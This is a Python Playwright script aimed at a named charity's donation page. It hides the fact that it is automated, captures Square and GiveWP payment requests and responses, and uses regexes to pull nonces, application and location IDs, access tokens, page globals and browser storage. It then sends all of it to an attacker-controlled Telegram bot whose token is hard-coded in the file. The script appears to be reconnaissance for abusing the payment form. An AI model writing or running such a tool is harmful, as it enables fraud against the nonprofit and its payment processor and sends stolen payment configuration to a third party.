#!/usr/bin/env python3
# ============================================================
#  extract_square.py — dump all Square/GiveWP data
# ============================================================

import asyncio
import json
import re
import time
import httpx
from playwright.async_api import async_playwright

TARGET_URL = "https://www.andrewscenter.com/donate/"
TG_BOT_TOKEN = "7327856614:AAG9fY6rjp_wPKTLNnQCgoZdzagla3h9-80"
TG_CHAT_ID = "6843321125"

DUMP = {
    "square_requests": [],
    "square_responses": [],
    "givewp_requests": [],
    "givewp_responses": [],
    "nonces": [],
    "location_ids": [],
    "application_ids": [],
    "access_tokens": [],
    "scripts": [],
    "html_snippets": [],
    "page_state": {},
}

U = ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
     "(KHTML, like Gecko) Chrome/139.0.0.0 Safari/537.36")


def log(msg):
    print(f"[EXTRACT] {msg}", flush=True)


async def tg(text):
    try:
        async with httpx.AsyncClient(timeout=30) as c:
            await c.post(
                f"https://api.telegram.org/bot{TG_BOT_TOKEN}/sendMessage",
                data={"chat_id": TG_CHAT_ID, "text": text[:4000]},
            )
    except Exception:
        pass


async def main():
    await tg("🔍 extract_square started")
    log("start")

    async with async_playwright() as pw:
        browser = await pw.chromium.launch(
            headless=True,
            args=["--no-sandbox", "--disable-setuid-sandbox",
                  "--disable-dev-shm-usage", "--disable-gpu",
                  "--disable-blink-features=AutomationControlled",
                  "--window-size=1280,900"],
        )
        ctx = await browser.new_context(
            user_agent=U,
            viewport={"width": 1280, "height": 900},
            locale="en-US",
            timezone_id="America/New_York",
        )
        await ctx.add_init_script("""
            Object.defineProperty(navigator, 'webdriver', {get: () => undefined});
        """)
        page = await ctx.new_page()

        # intercept all requests/responses
        async def on_request(req):
            url = req.url
            low = url.lower()

            if "square" in low or "givewp" in low or "pci-connect" in low:
                try:
                    body = req.post_data
                except Exception:
                    body = None
                entry = {
                    "method": req.method,
                    "url": url[:400],
                    "body": body[:5000] if body else None,
                    "headers": dict(req.headers),
                }

                if "square" in low:
                    DUMP["square_requests"].append(entry)
                if "givewp" in low:
                    DUMP["givewp_requests"].append(entry)

                # extract tokens from URL/body
                try:
                    if body:
                        for m in re.finditer(r'(cnon:[a-zA-Z0-9_\-]+)', body):
                            DUMP["nonces"].append(m.group(1))
                        for m in re.finditer(r'"locationId"\s*:\s*"([^"]+)"', body):
                            DUMP["location_ids"].append(m.group(1))
                        for m in re.finditer(r'applicationId["\s:=]+([A-Za-z0-9_\-]+)', body):
                            DUMP["application_ids"].append(m.group(1))
                        for m in re.finditer(r'access[_-]?token["\s:=]+([A-Za-z0-9_\-\.]+)', body, re.I):
                            DUMP["access_tokens"].append(m.group(1)[:200])
                except Exception:
                    pass

        async def on_response(resp):
            url = resp.url
            low = url.lower()
            if "square" in low or "givewp" in low or "pci-connect" in low:
                try:
                    txt = await resp.text()
                except Exception:
                    txt = ""
                entry = {
                    "status": resp.status,
                    "url": url[:400],
                    "body": txt[:5000],
                }
                if "square" in low:
                    DUMP["square_responses"].append(entry)
                if "givewp" in low:
                    DUMP["givewp_responses"].append(entry)

                # also extract from responses
                try:
                    for m in re.finditer(r'(cnon:[a-zA-Z0-9_\-]+)', txt):
                        DUMP["nonces"].append(m.group(1))
                    for m in re.finditer(r'"locationId"\s*:\s*"([^"]+)"', txt):
                        DUMP["location_ids"].append(m.group(1))
                    for m in re.finditer(r'applicationId["\s:=]+([A-Za-z0-9_\-]+)', txt):
                        DUMP["application_ids"].append(m.group(1))
                    for m in re.finditer(r'access[_-]?token["\s:=]+([A-Za-z0-9_\-\.]+)', txt, re.I):
                        DUMP["access_tokens"].append(m.group(1)[:200])
                except Exception:
                    pass

        page.on("request", on_request)
        page.on("response", on_response)

        try:
            log("loading page")
            await page.goto(TARGET_URL, wait_until="domcontentloaded", timeout=60000)
            await page.wait_for_timeout(5000)
            log("reloading")
            await page.reload(wait_until="domcontentloaded", timeout=60000)
            await page.wait_for_timeout(5000)
        except Exception as e:
            log(f"goto err: {e}")
            DUMP["errors"] = [str(e)]

        # scan all scripts for square config
        try:
            scripts = await page.evaluate("""() => {
                const out = [];
                document.querySelectorAll('script').forEach(s => {
                    const src = s.src || '';
                    const txt = s.textContent || '';
                    if (src.includes('square') || src.includes('squarecdn')) {
                        out.push({src: src});
                    }
                    if (txt.includes('Square') || txt.includes('square') || txt.includes('applicationId') || txt.includes('locationId')) {
                        out.push({text: txt.substring(0, 2000)});
                    }
                });
                return out;
            }""")
            DUMP["scripts"] = scripts
            log(f"scripts found: {len(scripts)}")
        except Exception as e:
            log(f"scripts err: {e}")

        # scan HTML for square config
        try:
            html = await page.evaluate("() => document.documentElement.outerHTML")
            for m in re.finditer(r'(applicationId|locationId|accessToken|square)[^<]{0,300}', html, re.I):
                DUMP["html_snippets"].append(m.group(0)[:400])
                if len(DUMP["html_snippets"]) >= 30:
                    break
            log(f"html snippets: {len(DUMP['html_snippets'])}")
        except Exception as e:
            log(f"html err: {e}")

        # scan window globals + localStorage + sessionStorage
        try:
            state = await page.evaluate("""() => {
                const d = {};
                // globals
                for (const k of Object.keys(window)) {
                    try {
                        const v = window[k];
                        if (typeof v === 'object' && v !== null) {
                            const s = JSON.stringify(v);
                            if (s && (s.includes('square') || s.includes('Square') || s.includes('locationId') || s.includes('applicationId'))) {
                                d['win_' + k] = s.substring(0, 2000);
                            }
                        }
                    } catch(e) {}
                }
                // storage
                try {
                    for (let i = 0; i < localStorage.length; i++) {
                        const k = localStorage.key(i);
                        d['ls_' + k] = (localStorage.getItem(k) || '').substring(0, 1000);
                    }
                } catch(e) {}
                try {
                    for (let i = 0; i < sessionStorage.length; i++) {
                        const k = sessionStorage.key(i);
                        d['ss_' + k] = (sessionStorage.getItem(k) || '').substring(0, 1000);
                    }
                } catch(e) {}
                return d;
            }""")
            DUMP["page_state"] = state
            log(f"page state keys: {len(state)}")
        except Exception as e:
            log(f"state err: {e}")

        await browser.close()

    # dedupe lists
    for k in ("nonces", "location_ids", "application_ids", "access_tokens"):
        DUMP[k] = list(set(DUMP[k]))

    # send to telegram
    summary = (
        f"🔍 extract_square summary\n"
        f"square_requests: {len(DUMP['square_requests'])}\n"
        f"square_responses: {len(DUMP['square_responses'])}\n"
        f"givewp_requests: {len(DUMP['givewp_requests'])}\n"
        f"givewp_responses: {len(DUMP['givewp_responses'])}\n"
        f"nonces: {len(DUMP['nonces'])}\n"
        f"location_ids: {len(DUMP['location_ids'])}\n"
        f"application_ids: {len(DUMP['application_ids'])}\n"
        f"access_tokens: {len(DUMP['access_tokens'])}\n"
        f"scripts: {len(DUMP['scripts'])}\n"
        f"html_snippets: {len(DUMP['html_snippets'])}\n"
        f"page_state_keys: {len(DUMP['page_state'])}"
    )
    log(summary)
    await tg(summary)

    if DUMP["nonces"]:
        await tg("🔑 NONCES:\n" + "\n".join(DUMP["nonces"][:10]))
    if DUMP["location_ids"]:
        await tg("📍 LOCATION IDS:\n" + "\n".join(DUMP["location_ids"][:10]))
    if DUMP["application_ids"]:
        await tg("🆔 APPLICATION IDS:\n" + "\n".join(DUMP["application_ids"][:10]))
    if DUMP["access_tokens"]:
        await tg("🔐 ACCESS TOKENS:\n" + "\n".join(DUMP["access_tokens"][:5]))

    # square requests (method + url + body)
    for i, r in enumerate(DUMP["square_requests"][:15]):
        body = r.get("body") or ""
        await tg(f"📤 SQ REQ #{i} {r['method']} {r['url']}\nBODY: {body[:2800]}")

    # square responses
    for i, r in enumerate(DUMP["square_responses"][:15]):
        await tg(f"📥 SQ RESP #{i} {r['status']} {r['url']}\nBODY: {r['body'][:2800]}")

    # givewp requests
    for i, r in enumerate(DUMP["givewp_requests"][:10]):
        body = r.get("body") or ""
        await tg(f"📤 GW REQ #{i} {r['method']} {r['url']}\nBODY: {body[:2800]}")

    # givewp responses
    for i, r in enumerate(DUMP["givewp_responses"][:10]):
        await tg(f"📥 GW RESP #{i} {r['status']} {r['url']}\nBODY: {r['body'][:2800]}")

    # scripts
    if DUMP["scripts"]:
        lines = []
        for s in DUMP["scripts"][:10]:
            if "src" in s:
                lines.append(f"src: {s['src'][:200]}")
            elif "text" in s:
                lines.append(f"text: {s['text'][:500]}")
        await tg("📜 SCRIPTS:\n" + "\n---\n".join(lines)[:3500])

    # page state
    if DUMP["page_state"]:
        ps = json.dumps(DUMP["page_state"], indent=2)
        await tg(f"🗂 PAGE STATE:\n{ps[:3500]}")

    with open("square_extract.json", "w") as f:
        json.dump(DUMP, f, indent=2)
    await tg(f"💾 saved square_extract.json ({len(json.dumps(DUMP))} bytes)")
    log("done")


if __name__ == "__main__":
    asyncio.run(main())
